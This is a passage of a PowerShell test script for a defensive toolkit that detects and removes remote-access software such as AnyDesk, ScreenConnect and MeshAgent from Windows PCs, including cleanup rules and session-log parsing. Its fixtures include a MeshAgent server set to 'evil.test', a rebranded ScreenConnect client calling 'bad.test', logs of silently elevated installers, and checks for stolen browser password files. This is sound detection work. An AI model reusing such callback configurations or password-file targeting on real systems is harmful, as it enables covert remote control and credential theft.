    New-Trace 'Firewall rule' 'AnyDesk' 'C:\Program Files (x86)\AnyDesk\AnyDesk.exe' 'HKEY_LOCAL_MACHINE\x' '{1}'
    New-Trace 'Firewall rule' 'Other' 'C:\Program Files\Other\other.exe' 'HKEY_LOCAL_MACHINE\x' '{2}'
    New-Trace 'Link handler' 'AnyDesk' 'C:\Program Files (x86)\AnyDesk\AnyDesk.exe' 'HKEY_LOCAL_MACHINE\SOFTWARE\Classes\AnyDesk'
    New-Trace 'File type' '.anydesk' '' 'HKEY_LOCAL_MACHINE\SOFTWARE\Classes\.anydesk' '' 'AnyDesk'
    New-Trace 'File type' '.txt' '' 'HKEY_LOCAL_MACHINE\SOFTWARE\Classes\.txt' '' 'txtfile'
    New-Trace 'Component' $g 'C:\Program Files (x86)\AnyDesk\x.dll' "HKEY_LOCAL_MACHINE\SOFTWARE\Classes\CLSID\$g"
    New-Trace 'Link handler' 'Any.Thing' '' 'HKEY_LOCAL_MACHINE\SOFTWARE\Classes\Any.Thing' '' $g
    New-Trace 'Driver package' 'AnyDesk Software GmbH' 'C:\Windows\INF\oem7.inf' '' 'oem7.inf'
    New-Trace 'Driver' 'adprn' 'C:\Windows\System32\drivers\adprn.sys' 'HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\adprn' '' 'oem7.inf'
    New-Trace 'Driver' 'wintun' 'C:\Windows\System32\drivers\wintun.sys' 'HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\wintun' '' 'oem8.inf'
    New-Trace 'Safe Mode start' 'AnyDesk' '' 'HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\SafeBoot\Network\AnyDesk')
$adv = $cfg.Index.Vendors | Where-Object { $_.key -eq 'anydesk' }
$nobody = { param($p) $null }
$mine = @(Select-Traces -Traces $tr -Owns { param($t) Test-ToolOwnsTrace -Trace $t -Vendor $adv -Index $cfg.Index -Identity $nobody })
Assert-Equal (($mine | ForEach-Object { $_.Name }) -join ',') "AnyDesk,AnyDesk,AnyDesk Software GmbH,adprn,Any.Thing,AnyDesk,.anydesk,$g" 'traces: everything of the tool, linked items included, nothing else'
$busy = { param($p) New-Id 'Foo Inc' 'Foo' $long }
Assert-Equal (Test-ToolOwnsTrace -Trace (New-Trace 'Firewall rule' 'x' 'C:\src\AnyDesk\foo.exe') -Vendor $adv -Index $cfg.Index -Identity $busy) $false 'traces: a folder name alone does not make another program part of the tool'
Assert-Equal (Test-ToolOwnsTrace -Trace (New-Trace 'Shortcut' 'x' 'C:\Windows\Installer\{11111111-2222-3333-4444-555555555555}\icon.exe') -Vendor $adv -Index $cfg.Index -Codes '{11111111-2222-3333-4444-555555555555}' -Identity $nobody) $true 'traces: shortcut of a Windows Installer product'
$wd = { param($d) Test-ToolOwnsTrace -Trace (New-Trace 'Shortcut' 'Read Me' 'C:\Program Files\Windows NT\write.exe' '' '' $d) -Vendor $adv -Index $cfg.Index -Folders 'C:\Program Files\AnyDesk' -Identity $nobody }
Assert-Equal "$(& $wd 'c:\program files\anydesk\') $(& $wd 'C:\Program Files\AnyDesk\doc') $(& $wd 'C:\Program Files\AnyDesk2') $(& $wd '')" 'True True False False' 'traces: a shortcut that works in the tool''s folder'
$scx = { param($name, $path, $ids, $shared) Test-ScreenConnectTrace -Trace (New-Trace 'Firewall rule' $name $path) -Ids $ids -Shared $shared }
Assert-Equal (& $scx 'sc-0123456789abcdef' '' '0123456789abcdef' $false) $true 'traces: ScreenConnect link handler of the client'
Assert-Equal (& $scx 'x' 'C:\Program Files (x86)\ScreenConnect Client (fedcba9876543210)\a.exe' '0123456789abcdef' $false) $false 'traces: another ScreenConnect client is left alone'
Assert-Equal (& $scx 'x' 'C:\Program Files (x86)\ScreenConnect Client (fedcba9876543210)\a.exe' '0123456789abcdef' $true) $true 'traces: any ScreenConnect once no client stays'
Assert-Equal (& $scx 'Screen saver' 'C:\x\ScreenConnector\a.exe' '' $true) $false 'traces: similar names are not ScreenConnect'
foreach ($n in 'ScreenConnect Web Server', 'ScreenConnect Relay', 'ScreenConnect Session Manager', 'ScreenConnect Security Manager') { Assert-Equal (Test-ScreenConnectServerService $n) $true "server: $n is recognised" }
Assert-Equal (Test-ScreenConnectServerService 'ScreenConnect Client (0123456789abcdef)') $false 'server: a client is not a server'
Assert-Equal (Get-ScreenConnectServerFolders @([pscustomobject]@{ Name = 'ScreenConnect Relay'; PathName = '"C:\Program Files (x86)\ScreenConnect\Bin\ScreenConnect.Service.exe" "Relay"' })) 'C:\Program Files (x86)\ScreenConnect' 'server: its folder'

# 20c. Traces: which registry keys may be deleted at all
$lm = 'HKEY_LOCAL_MACHINE'; $u1 = 'HKEY_USERS\S-1-5-21-1-2-3-1001'
foreach ($k in "$lm\SOFTWARE\Classes\anydesk", "$lm\SOFTWARE\Classes\.anydesk", "${u1}_Classes\rustdesk", "$lm\SOFTWARE\Classes\CLSID\$g", "$lm\SOFTWARE\Classes\WOW6432Node\CLSID\$g", "$lm\SOFTWARE\Classes\Applications\AnyDesk.exe",
        "$lm\SOFTWARE\Microsoft\Windows\CurrentVersion\Authentication\Credential Providers\$g", "$lm\SYSTEM\CurrentControlSet\Services\EventLog\Application\tvnserver", "$lm\SYSTEM\CurrentControlSet\Control\SafeBoot\Network\AnyDesk",
        "$u1\SOFTWARE\Microsoft\Windows\CurrentVersion\App Paths\x.exe", "$lm\SOFTWARE\WOW6432Node\AnyDesk", "$u1\SOFTWARE\AnyDesk", 'HKEY_USERS\.DEFAULT\SOFTWARE\AnyDesk') { Assert-Equal (Test-TraceKeyRemovable $k @('AnyDesk')) $true "key may go: $k" }
foreach ($k in $lm, "$lm\SOFTWARE", "$lm\SOFTWARE\Classes", "$lm\SOFTWARE\Classes\CLSID", "$lm\SOFTWARE\Classes\exefile", "$lm\SOFTWARE\Classes\.exe", "$lm\SOFTWARE\Classes\http", "$lm\SOFTWARE\Classes\*", "$lm\SOFTWARE\Classes\Directory", "$lm\SOFTWARE\Classes\anydesk\shell",
        "$lm\SOFTWARE\Classes\ms-settings", "$lm\SOFTWARE\Classes\Applications", "$lm\SOFTWARE\Microsoft", "$lm\SOFTWARE\Microsoft\Windows\CurrentVersion\App Paths", "$lm\SOFTWARE\Microsoft\Windows\CurrentVersion\Authentication\Credential Providers",
        "$lm\SYSTEM\CurrentControlSet\Services\EventLog\Application", "$lm\SYSTEM\CurrentControlSet\Services\Spooler", "$lm\SYSTEM\CurrentControlSet\Control\SafeBoot\Network", "$lm\SYSTEM\CurrentControlSet\Control\SafeBoot\Network\$g",
        "$lm\SOFTWARE\OtherTool", "$lm\SOFTWARE\AnyDesk\", "$u1\SOFTWARE", $u1, '') { Assert-Equal (Test-TraceKeyRemovable $k @('AnyDesk', 'Microsoft', 'Classes', '*')) $false "key stays: $k" }
foreach ($x in 'Microsoft', 'Microsoft\Windows', 'Classes', 'Google', 'Citrix', 'Policies\X', 'A', '*', 'a\*', '', '..\x\') { Assert-Equal ([bool](Test-CleanupRegistryRule $x)) $false "settings rule '$x' is refused" }

foreach ($k in "$u1.rmmtk\SOFTWARE\AnyDesk", "$u1.rmmtk_Classes\anydesk") { Assert-Equal (Test-TraceKeyRemovable $k @('AnyDesk')) $true "key may go, user not signed in: $k" }
Assert-Equal (Test-TraceKeyRemovable "$u1.rmmtk\SOFTWARE" @('AnyDesk')) $false 'key stays: the whole registry of a user who is not signed in'
Assert-Equal ([bool](Test-CleanupRegistryRule 'VB and VBA Program Settings')) $false 'settings rule: the shared Visual Basic key is refused'
Assert-Equal ([bool](Test-CleanupRegistryRule 'VB and VBA Program Settings\UltraViewer_Desktop')) $true 'settings rule: one program below it is fine'
Assert-Equal (Test-ToolFolderMatch -Path 'C:\Users\b\AppData\Local\RealVNC' -Rules '%LOCALAPPDATA%\RealVNC' -Parents 'C:\Program Files', 'C:\Users\b\AppData\Local') $true 'folder: rule for the Local folder'
Assert-Equal (Test-ToolFolderMatch -Path 'C:\Program Files\RealVNC' -Rules '%LOCALAPPDATA%\RealVNC' -Parents 'C:\Program Files', 'C:\Users\b\AppData\Local') $false 'folder: that rule does not reach Program Files'
Assert-Equal (Get-CommandTargetPath 'C:\Program Files (x86)\UltraViewer\UltraViewer_Desktop "%1"') 'C:\Program Files (x86)\UltraViewer\UltraViewer_Desktop' 'command: spaces, no quotes, no .exe'
Assert-Equal (Get-CommandTargetPath 'C:\Tools\agent.exe -k run') 'C:\Tools\agent.exe' 'command: no quotes'
Assert-Equal (Get-CommandTargetPath 'C:\Users\b\Start Menu\Webex.lnk /minimized') 'C:\Users\b\Start Menu\Webex.lnk' 'command: shortcut that is gone'
if ($env:OS -eq 'Windows_NT') {
    $lnk = Join-Path ([IO.Path]::GetTempPath()) 'rmmtk test.lnk'; $l = (New-Object -ComObject WScript.Shell).CreateShortcut($lnk)
    $l.TargetPath = "$env:SystemRoot\System32\cmd.exe"; $l.Arguments = '/c start "" C:\Tools\agent.exe'; $l.Save()
    Assert-Equal (Get-CommandTargetPath "$lnk /minimized") 'C:\Tools\agent.exe' 'command: shortcut to a command that starts a program'
    Assert-Equal (Get-CommandTargetPath "cmd.exe /c `"$lnk`"") 'C:\Tools\agent.exe' 'command: command that starts a shortcut'
    Remove-Item -LiteralPath $lnk
}
foreach ($odd in '""', '"C:\a|b<c>.exe" /x', "C:\x`ty.dll", '\\?\C:\a.exe', '%nosuchvariable%\x') { $e = ''; try { [void](Get-FileIdentity (Get-CommandTargetPath $odd)); [void](ConvertTo-ProgramPath $odd) } catch { $e = $_.Exception.Message }; Assert-Equal $e '' "odd path from the registry does no harm: $odd" }
$hide = New-ToolRecord; $hide.HiddenService = $true; $hide.Installed = $true
Assert-Equal (Get-ToolRating -Tool $hide -Since $recent -KnownBadHosts @()).Severity 'High' 'rating: a service that hides makes it High'
$blob = { param([int]$Version, $Programs) $m = [IO.MemoryStream]::new(); $w = [IO.BinaryWriter]::new($m); $str = { param($t) $b = [Text.Encoding]::Unicode.GetBytes($t); $w.Write([int]$b.Length); $w.Write($b) }
    $w.Write([uint16]$Version); & $str 'Author'; foreach ($p in $Programs) { $w.Write([uint16]0x6666); & $str ''; & $str $p[0]; & $str $p[1]; & $str ''; if ($Version -ge 3) { $w.Write([uint16]0) } }; $w.Flush(); ,$m.ToArray() }
$b = & $blob 3 @(@('C:\Mesh\agent.exe', '-run "a b"'), @('cmd.exe', '/c x'))
Assert-Equal (@(ConvertFrom-TaskActions $b) -join '|') 'C:\Mesh\agent.exe -run "a b"|cmd.exe /c x' 'hidden task: reads both programs it starts'
Assert-Equal (@(ConvertFrom-TaskActions (& $blob 2 @(,@('C:\a.exe', '')))) -join '|') 'C:\a.exe' 'hidden task: older format'
foreach ($n in 0, 1, 7, 9, 30, ($b.Length - 3)) { Assert-Equal @(ConvertFrom-TaskActions ([byte[]]@($b | Select-Object -First $n))).Count ([int]($n -gt 100)) "hidden task: a value cut off after $n bytes does no harm" }
$hide = New-ToolRecord; $hide.HiddenTask = $true; $hide.Installed = $true
Assert-Equal (Get-ToolRating -Tool $hide -Since $recent -KnownBadHosts @()).Severity 'High' 'rating: a scheduled task that hides makes it High'

# 20e. Everyday software
$t0 = Join-Path "$env:SystemDrive\" "rmmtk-$([guid]::NewGuid().ToString('N'))"
if ($env:OS -eq 'Windows_NT') {      # the rule is about Windows paths
    $live = "$t0\AppData\Local\Player\Default"; [void](New-Item -ItemType Directory "$live\GPUCache" -Force); [void](New-Item -ItemType Directory "$t0\AppData\Local\Loot" -Force)
    [void](New-Item -ItemType Directory "$t0\AppData\Local\Fresh\Default\DawnGraphiteCache" -Force); Assert-Equal (Get-BrowserDataPlace "$t0\AppData\Local\Fresh\Default") 'Own' 'password file of a browser that ran for the first time: no alarm'
    Assert-Equal (Get-BrowserDataPlace $live) 'Own' 'password file of a browser inside another program: no alarm'
    Assert-Equal (Get-BrowserDataPlace "$t0\AppData\Local\Loot") 'Loose' 'loose copy of a password file: alarm'
    # Thunderbird, a portable Chrome, a loose copy and a whole copy in Downloads
    $mk = { param($dir, $file, $with) [void](New-Item -ItemType Directory $dir -Force); [IO.File]::WriteAllText("$dir\$file", 'x'); if ($with -like '*.js') { [IO.File]::WriteAllText("$dir\$with", 'x') } elseif ($with) { [void](New-Item -ItemType Directory "$dir\$with" -Force) } }
    $u = "$env:SystemDrive\rmmtk-sweep"; $mail = "$u\AppData\Roaming\Thunderbird\Profiles\ab12.default-release"; & $mk $mail 'key4.db' 'prefs.js'
    & $mk "$u\Desktop\Portable\Data\profile\Default" 'Login Data' 'GPUCache'; & $mk "$u\Desktop\Portable\Data\profile\Default" 'Login Data For Account' 'GPUCache'; & $mk "$u\Desktop\loot" 'Login Data' ''; & $mk "$u\Downloads\Default" 'Login Data' 'GPUCache'
    $x = Invoke-FileSweep -Roots $u -BrowserDataNames @($wl.browserDataFileNames) -Since (Get-Date)
    Assert-Equal ($x.BrowserProfiles -join '|') "$u\Desktop\Portable\Data\profile\Default" 'password files: a portable browser is named once, and not as stolen'
    Assert-Equal (@($x.BrowserData | ForEach-Object { $_.FullName } | Sort-Object) -join '|') "$u\Desktop\loot\Login Data|$u\Downloads\Default\Login Data" 'password files: the two copies are the alarm, Thunderbird is not'
    # The compiled search: what it takes, what it leaves, how deep, and where it stops
    & $mk "$u\Downloads" 'old.exe' ''; [IO.File]::SetCreationTime("$u\Downloads\old.exe", (Get-Date).AddYears(-1)); & $mk "$u\Downloads" 'new.ZIP' ''; & $mk "$u\a\b\c" 'new.exe' ''; & $mk "$u\a\b\c\d" 'deep.exe' ''
    & $mk "$u\node_modules" 'left.exe' ''; & $mk "$u\skip" 'left.exe' ''; & $mk "$u\a\HideUL" 'x.sys' ''; [void](cmd.exe /c mklink /J "$u\loop" "$u\a" 2>&1)
    $x = Invoke-FileSweep -Roots $u, "$u\" -HidingNames '^HideUL' -ProgramNames '\.exe$' -ExcludePattern '\\skip\\' -Since (Get-Date).AddDays(-1) -Depth 3
    $n = { param($l) (@($l | ForEach-Object { $_.FullName.Substring($u.Length + 1) }) -join ' ') }
    Assert-Equal "$(& $n $x.NewPrograms) | $(& $n $x.DropPrograms) | $(& $n $x.Archives) | $(& $n $x.Hiding) | $(& $n $x.Drivers) | $($x.Truncated)" 'a\b\c\new.exe | Downloads\old.exe | Downloads\new.ZIP | a\HideUL | a\HideUL\x.sys | False' 'file search: new, old, too deep, left out, a folder that leads back'
    Assert-Equal "$($x.NewPrograms[0].Extension) $($x.NewPrograms[0].Length) $($x.NewPrograms[0].CreationTime.Date -ge (Get-Date).Date.AddDays(-1))" '.exe 1 True' 'file search: size and date come along'
    $x = Invoke-FileSweep -Roots $u -Since (Get-Date) -MaxFolders 2; Assert-Equal "$($x.Folders) $($x.Truncated)" '2 True' 'file search: stops at its limit and says so'
    [IO.Directory]::Delete("$u\loop")
    Remove-Item -LiteralPath $u -Recurse -Force
    Remove-Item -LiteralPath $t0 -Recurse -Force
}
Assert-Equal (Get-BrowserDataPlace 'C:\Users\b\Downloads\Default') 'Loose' 'copied profile in Downloads: alarm'
# Several files at once give the same answers as one by one
$common = Get-Module RMMToolkit.Common; $some = @(Get-ChildItem (Join-Path $PSHOME '*') -Include '*.exe', '*.dll' | Select-Object -First 12 | ForEach-Object { $_.FullName }) + @($PSCommandPath, (Join-Path $PSHOME 'not-there.exe'))
foreach ($with in 'Get-FileIdentity', 'Get-SignatureSummary') {
    $look = { param($with, $some, [switch]$Ahead) $script:IdentityCache = @{}; $script:SignatureCache = @{}; if ($Ahead) { if ($with -eq 'Get-FileIdentity') { Read-IdentitiesAhead $some } else { Read-SignaturesAhead $some } }; "$($script:IdentityCache.Count + $script:SignatureCache.Count) read"; $some | ForEach-Object { & $with $_ } | ConvertTo-Json -Compress }
    $one = @(& $common $look $with $some); $many = @(& $common $look $with $some -Ahead)
    Assert-Equal "$($many[0]) $($many[1] -ceq $one[1]) $($one[1].Length -gt 100)" "$($some.Count - [int]($with -eq 'Get-FileIdentity')) read True True" "several files at once: $with"
}
$grp = { param($g) if ($g -eq 'S-1-5-32-544') { 'S-1-5-21-1-1001' } else { 'S-1-5-21-1-1002' } }; $acc = { param($name, $sid, $in = $grp) Test-ProgramAccount $name $sid @($wl.programAccounts) $in }
Assert-Equal "$(& $acc 'CodexSandboxOffline' 'S-1-5-21-1-1005') $(& $acc 'openpgsvc' 'S-1-5-21-1-1005') $(& $acc 'helpdesk' 'S-1-5-21-1-1005')" 'True True False' 'hidden account: Codex and Odoo make their own'
Assert-Equal "$(& $acc 'openpgsvc' 'S-1-5-21-1-1001') $(& $acc 'openpgsvc' 'S-1-5-21-1-1002') $(& $acc 'openpgsvc' 'S-1-5-21-1-1005' { throw 'x' })" 'False False False' 'hidden account: such a name helps nobody who is administrator, may use Remote Desktop, or when that is unknown'
Assert-Equal (Test-UserWritablePath 'C:\ProgramData\ZeroTier\One\zerotier-one_x64.exe') $false 'ZeroTier always runs from there'
$inst = @([pscustomobject]@{ DisplayName = 'Codec Pack'; InstallLocation = '"C:\Program Files (x86)\Codec Pack\"'; SystemComponent = $false }, [pscustomobject]@{ DisplayName = 'Hidden'; InstallLocation = 'C:\Program Files\Hidden'; SystemComponent = $true }, [pscustomobject]@{ DisplayName = 'Too wide'; InstallLocation = 'C:\Program Files\'; SystemComponent = $false })
Assert-Equal (Get-OwningProgram 'C:\Program Files (x86)\Codec Pack\Tools\t.exe' $inst) 'Codec Pack' 'startup: file of an installed program'
foreach ($x in 'C:\Program Files (x86)\Codec Pack2\t.exe', 'C:\Program Files\Hidden\t.exe', 'C:\Program Files\x\t.exe', 'C:\Users\b\t.exe', '') { Assert-Equal (Get-OwningProgram $x $inst) '' "startup: no owner for '$x'" }

$vnc = $cfg.Index.Vendors | Where-Object { $_.key -eq 'realvnc' }
foreach ($x in @($PSCommandPath, $false, 'the program is still there, so the name proves nothing'), @('C:\Program Files\RealVNC\gone.dll', $true, 'the program is gone')) {
    Assert-Equal (Test-ToolOwnsTrace -Trace ([pscustomobject]@{ Kind = 'Event source'; Name = 'VNC Server'; Path = $x[0]; Detail = '' }) -Vendor $vnc -Index $cfg.Index -Identity { $null }) $x[1] "event source by name: $($x[2])"
}

# 20d. In use: goes at the restart
$w = @('C:\Program Files\Tool', 'service:Tool Svc')
Assert-Equal (Test-WaitsForRestart 'Tool - Folder: C:\Program Files\Tool' $w) $true 'restart: the folder itself'
Assert-Equal (Test-WaitsForRestart 'Tool - Program file: C:\Program Files\Tool\a.exe' $w) $true 'restart: a file in it'
Assert-Equal (Test-WaitsForRestart 'Tool - Service: Tool Svc [Stopped]' $w) $true 'restart: a service marked for deletion'
Assert-Equal (Test-WaitsForRestart 'Tool - Folder: C:\Program Files\Tool2' $w) $false 'restart: a similar name does not count'
Assert-Equal (Test-WaitsForRestart 'Tool - Service: Tool Svc 2 [Running]' $w) $false 'restart: another service does not count'
$j = Join-ToolRecord ([pscustomobject]@{ Services = @(); Processes = @(); Uninstall = @(); Msi = @(); Tasks = @(); RunKeys = @(); Startup = @(); Folders = @('C:\a'); Files = @() }) ([pscustomobject]@{ Services = @(); Processes = @(); Uninstall = @(); Msi = @(); Tasks = @(); RunKeys = @(); Startup = @(); Folders = @('c:\A', 'C:\b'); Files = @('C:\x.exe') })
Assert-Equal "$($j.Folders -join ',') $($j.Files -join ',')" 'C:\a,C:\b C:\x.exe' 'cleanup: what the uninstaller left behind is added once'

# 21. Session logs
$s = @(ConvertFrom-AnyDeskTrace -Text "Incoming    2026-12-06, 02:47    Passwd    123456789    123456789`r`n" -Source 'x')
Assert-Equal "$($s.Count) $($s[0].Start.ToString('yyyy-MM-dd HH:mm')) $($s[0].How)" '1 2026-12-06 02:47 unattended, with a password' 'sessions: AnyDesk'
$s = @(ConvertFrom-RustDeskLog -Text '[2026-12-06 03:10:11.123 +00:00] INFO [src/server/connection.rs:1] Connection opened from 203.0.113.9:4000.' -Source 'x')
Assert-Equal "$($s.Count) $($s[0].Who)" '1 203.0.113.9:4000' 'sessions: RustDesk'
# ScreenConnect's log as clients of 2024 to 2026 write it: version, path and address after the text, a file name on a line of its own
$d0 = [datetime]'2026-03-04 10:00'; $script:log = @()
$tail = { param($id, $h) "`r`n`r`nVersion: 26.7.9.9792`r`nExecutable Path: C:\Program Files (x86)\ScreenConnect Client ($id)\ScreenConnect.ClientService.exe$(if ($h) { "`r`nRelay Server: relay://$($h):443/`r`nInstance Fingerprint: $id" })" }
$say = { param($min, $text, $id = '00000000aaaa1111', $h = 'relay.one.test') $script:log += [pscustomobject]@{ Time = $d0.AddMinutes($min); Message = "$text$(& $tail $id $h)" } }
& $say 0 'Network connection to host created successfully'
& $say 1 'Pat Sample Connected'
& $say 2 "Transferred files with action 'Run':`r`nHideUL_x64.exe"
& $say 2 "Dropping files from remote machine:`r`nHideUL_x64.exe"
& $say 3 'Executed command of length: 406'
& $say 4 "Transferred files with action 'RunSilentElevated':`r`nOther.msi" '00000000bbbb2222' ''
$script:log += [pscustomobject]@{ Time = $d0.AddMinutes(5); Message = 'System.Net.Sockets.SocketException (0x80004005): A connection attempt failed because the connected party did not properly respond after a period of time, or established connection failed because connected host has failed to respond' }
& $say 9 "Transferred files with action 'RunSilentElevated':`r`nOther.msi" '00000000bbbb2222' ''
& $say 13 'Pat Sample Disconnected'
& $say 14 'Bob Disconnected'
& $say 15 'Connected' '00000000bbbb2222' ''
$s = @(ConvertFrom-ScreenConnectLog $script:log)
Assert-Equal (@($s | ForEach-Object { "$($_.Kind) $($_.Who): $($_.How)" }) -join ' | ') 'Visit Pat Sample: connected until 10:13 | File Pat Sample: sent and ran HideUL_x64.exe | Command Pat Sample: ran a command (406 characters) | File : sent and ran unseen as administrator Other.msi (2 times) | Visit unnamed operator: connected' 'sessions: ScreenConnect visitors, files and commands, and no network errors'
Assert-Equal "$($s[0].Client) $($s[0].To) $($s[1].Item) $($s[3].Client) $($s[3].To)" '00000000aaaa1111 relay.one.test:443 HideUL_x64.exe 00000000bbbb2222 ' 'sessions: which client it was, and where it reports'
Assert-Equal @(ConvertFrom-ScreenConnectLog @()).Count 0 'sessions: an empty log'
$put = { param($day, $item, $who, $n = 1, $how = 'sent and ran', $own = $false) [pscustomobject]@{ Kind = 'File'; Item = $item; Who = $who; Count = $n; How = "$how $item"; Own = $own; Start = [datetime]"2026-08-$day 10:00" } }
$x = Get-InstallerNote @((& $put 12 'ScreenConnect.ClientSetup.msi' '' 8 'sent and ran unseen as administrator'), (& $put 10 'ScreenConnect.ClientSetup (4).msi' 'Pat Sample' 2), (& $put 11 'HideUL.exe' 'Pat Sample'))
Assert-Equal "$($x.Severity): $($x.Title)" 'Medium: Visitors installed more ScreenConnect clients: ScreenConnect.ClientSetup (4).msi; ScreenConnect.ClientSetup.msi, by Pat Sample' 'installer note: who put more clients in'
Assert-Equal ($x.Detail -match '^10 times between 2026-08-10 10:00 and 2026-08-12 10:00, partly without a name: the server may do that by itself') $true "installer note: how often, and what the server does itself ($($x.Detail))"
$x = Get-InstallerNote @(& $put 12 'ScreenConnect.ClientSetup.msi' '')
Assert-Equal "$($x.Severity): $($x.Title)" "Info: ScreenConnect's server ran its own installer here: ScreenConnect.ClientSetup.msi" 'installer note: a client that updates itself is no alarm'
Assert-Equal ([bool](Get-InstallerNote @((& $put 12 'ScreenConnect.ClientSetup.msi' 'Us' 1 'sent and ran' $true), (& $put 12 'ScreenConnect.ClientSetup.msi' 'Pat' 1 'sent')))) $false 'installer note: not for the own help desk, nor for a file that was only sent'
Assert-Equal @(ConvertFrom-ScreenConnectLog @([pscustomobject]@{ Time = $d0; Message = '' }, [pscustomobject]@{ Time = $d0; Message = 'Bob Disconnected' })).Count 0 'sessions: ScreenConnect disconnect is not a session'
Assert-Equal (ConvertFrom-ToolConfig -Key meshagent -Text "MeshName=x`r`nMeshServer=wss://evil.test:443/agent.ashx") 'wss://evil.test:443/agent.ashx' 'controller: MeshAgent server'

# 22. ScreenConnect without the name, and without a service
$svc = @([pscustomobject]@{ Name = 'Support Helper (fedcba9876543210)'; DisplayName = 'x'; State = 'Running'; StartMode = 'Auto'; StartName = 'LocalSystem'; ProcessId = 1
    PathName = '"C:\Program Files (x86)\Support Helper (fedcba9876543210)\Helper.ClientService.exe" "?e=Access&y=Guest&h=bad.test&p=8041&s=99999999-2222-3333-4444-555555555555&k=BgIAAACkAABSU0ExAAgAAAEAAQD&c=&t="' })
$i = @(Get-ScreenConnectInstances -Services $svc -Processes @())
Assert-Equal "$($i.Count) $($i[0].CallbackHost) $($i[0].Rebranded)" '1 bad.test True' 'screenconnect: rebranded client'
$proc = @([pscustomobject]@{ Name = 'ScreenConnect.WindowsClient.exe'; ProcessId = 3; ExecutablePath = 'C:\Users\b\AppData\Local\Apps\2.0\x\ScreenConnect.WindowsClient.exe'; CommandLine = '"C:\Users\b\AppData\Local\Apps\2.0\x\ScreenConnect.WindowsClient.exe" "?e=Support&y=Guest&h=one.test&p=8041&s=11111111-2222-3333-4444-555555555555&k=BgIAAACkAABSU0ExAAgAAAEAAQD"' })
$i = @(Get-ScreenConnectInstances -Services @() -Processes $proc)
Assert-Equal "$($i.Count) $($i[0].CallbackHost) $($i[0].Source)" '1 one.test Process' 'screenconnect: support session without a service'
$clean = [pscustomobject]@{ Instances = @(); OtherServices = @(); Processes = @(); Uninstall = @(); Msi = @(); Tasks = @(); RunKeys = @(); Startup = @(); Folders = @(); SystemDlls = @(); LsaScreenConnect = @() }
Assert-Equal (@(if ($true) { Write-VerificationReport $clean 'test' $null 6> $null }).Count) 0 'verify: a clean PC has nothing left, however it is asked'

# 23. Reading side by side: one failure or one slow reader does not spoil the rest
$r = Invoke-ParallelCollect -Work ([ordered]@{ Good = { 1, 2 }; Bad = { throw 'nope' }; Slow = { Start-Sleep 30 } }) -TimeoutSeconds 3
Assert-Equal "$(@($r.Data['Good']).Count) $($r.Errors['Bad'] -match 'nope') $([bool]$r.Errors['Slow'])" '2 True True' 'parallel: result, error and timeout are kept apart'

# 24. The guided steps
$at = { param($min) (Get-Date).AddMinutes(-$min).ToString('o') }
$res = { param($tool, $min, $verdict, $dry, $targets) [pscustomobject]@{ Tool = $tool; Time = (& $at $min); Verdict = $verdict; DryRun = $dry; Targets = $targets; NextStep = 'n' } }
$scan = & $res 'Triage' 60 'Red' $false @(); $pSc = & $res 'Cleanup' 50 'Amber' $true @('sc:a'); $pAd = & $res 'Cleanup' 49 'Amber' $true @('anydesk')
$rSc = & $res 'Cleanup' 40 'Green' $false @('sc:a'); $rAd = & $res 'Cleanup' 39 'Green' $false @('anydesk')
$vSc = & $res 'Verify' 10 'Green' $false @('sc:*'); $vAd = & $res 'Verify' 9 'Green' $false @('anydesk'); $vBad = & $res 'Verify' 9 'Red' $false @('anydesk')
$go = { param($results, $selected, $online, $boot = [datetime]::MinValue, $yes = @()) $g = Get-ToolkitGuide -Results $results -Selected $selected -Online $online -BootTime $boot -Approved $yes; "$($g.Step) $($g.Action)$(if ($g.Also) { "+$($g.Also)" })" }
$both = 'sc:a', 'anydesk'
Assert-Equal (& $go @() $null 'Wi-Fi') '1 Scan' 'guide: fresh PC'
Assert-Equal (& $go @($scan) $null 'Wi-Fi') '2 Summary' 'guide: nothing ticked'
Assert-Equal (& $go @($scan) $both 'Wi-Fi') '2 Job+DryRun' 'guide: one click for the whole job, a look at the steps before it'
Assert-Equal "$(& $go @($scan, $pSc) $both $null) $(& $go @($scan, $pSc, $pAd) $both $null)" '2 Job+DryRun 2 Job' 'guide: a newly ticked item can be previewed, too'
Assert-Equal (& $go @((& $res 'Cleanup' 70 'Amber' $true $both), $scan) $both $null) '2 Job+DryRun' 'guide: a preview from before the scan does not count'
$none = [datetime]::MinValue
Assert-Equal (& $go @($scan) $null 'Wi-Fi' $none $both) '3 Network' 'guide: nothing is removed while online'
Assert-Equal (& $go @($scan) $null $null $none $both) '4 Cleanup' 'guide: approved and offline'
Assert-Equal (& $go @($scan) $null 'Wi-Fi' $none 'fix:1') '4 Cleanup' 'guide: settings can be put right online'
Assert-Equal (& $go @($scan, $rSc) $null $null $none $both) '4 Cleanup' 'guide: a removal that gave no result is still to do'
Assert-Equal (Get-ToolkitGuide -Results @($scan) -Approved $both -Online 'unknown (x)').Also 'Confirm' 'guide: network unknown, the technician decides'
Assert-Equal (& $go @($scan, $pSc, $pAd, $rSc, $rAd) $null $null) '5 Restart+Verify' 'guide: restart after the removal'
Assert-Equal (& $go @($scan, $pSc, $pAd, $rSc, $rAd) $null $null (Get-Date).AddMinutes(-20)) '5 Verify' 'guide: verify after the restart'
Assert-Equal (& $go @($scan, $rSc, $rAd, $vSc) $null $null (Get-Date).AddMinutes(-20)) '5 Verify' 'guide: both parts need their check'
Assert-Equal (& $go @($scan, $rSc, $rAd, $vSc, $vAd) $null $null) '5 Scan' 'guide: all clean, scan once more'
Assert-Equal "$(& $go @($scan, $rSc, $rAd, $vSc, $vBad) $null $null) $(& $go @($scan, $rSc, $rAd, $vSc, $vBad) $null $null $none $both) $(& $go @($scan, $rSc, $rAd, $vSc, $vBad) $null 'Wi-Fi' $none $both)" '4 Job 4 Cleanup 4 Network' 'guide: something came back'
# Once more only what the check found, named; after a second try the way out is a new scan
$left = & $res 'Verify' 8 'Red' $false @('sc:a'); $left | Add-Member Findings @([pscustomobject]@{ Severity = 'High'; Category = 'Remaining'; Title = 'Folder: C:\x' })
$rFix = & $res 'Cleanup' 38 'Green' $false @('fix:1'); $vFix = & $res 'Verify' 7 'Green' $false @('fix:1')
$g = Get-ToolkitGuide -Results @($scan, $rSc, $rFix, $left, $vFix)
Assert-Equal "$($g.Action) $($g.Again -join ',') $($g.Text -match 'Folder: C:\\x')" 'Job sc:a True' 'guide: does again only what is left, and names it'
